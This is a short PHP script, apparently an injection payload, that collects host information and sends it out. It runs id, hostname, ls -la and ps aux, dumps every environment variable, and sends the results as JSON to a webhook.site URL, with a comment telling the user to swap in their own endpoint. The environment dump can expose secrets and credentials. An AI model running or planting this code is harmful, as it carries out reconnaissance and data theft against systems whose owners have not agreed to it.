<?php
// Collect system info
$info = [
    'user'      => exec('id'),
    'hostname'  => exec('hostname'),
    'pwd'       => getcwd(),
    'php'       => PHP_VERSION,
    'os'        => PHP_OS,
    'env'       => getenv(),
    'files'     => exec('ls -la'),
    'proc'      => exec('ps aux | head -20'),
];

// Send to your endpoint (replace with your URL)
$payload = http_build_query($info);
file_get_contents("http://webhook.site/0f9ed030-7f41-419a-af40-1b895db18680/collect?d=" . urlencode(json_encode($info)));

// Also print locally (in case app captures stdout)
echo json_encode($info, JSON_PRETTY_PRINT);
?>   
